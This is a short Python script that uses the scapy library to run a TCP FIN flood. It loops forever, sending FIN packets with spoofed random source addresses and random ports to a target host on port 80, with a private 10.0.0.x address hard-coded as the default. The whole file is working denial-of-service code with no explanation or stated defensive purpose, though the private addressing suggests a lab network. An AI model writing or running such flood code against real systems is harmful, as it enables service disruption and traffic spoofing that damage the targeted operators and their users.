from scapy.all import *
import random

def fin_flood(target_ip, target_port):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        tcp = TCP(sport=random.randint(1024,65535), dport=target_port, flags="F")
        pkt = ip/tcp
        send(pkt, verbose=False)

if __name__ == "__main__":
    fin_flood("10.0.0.3", 80)
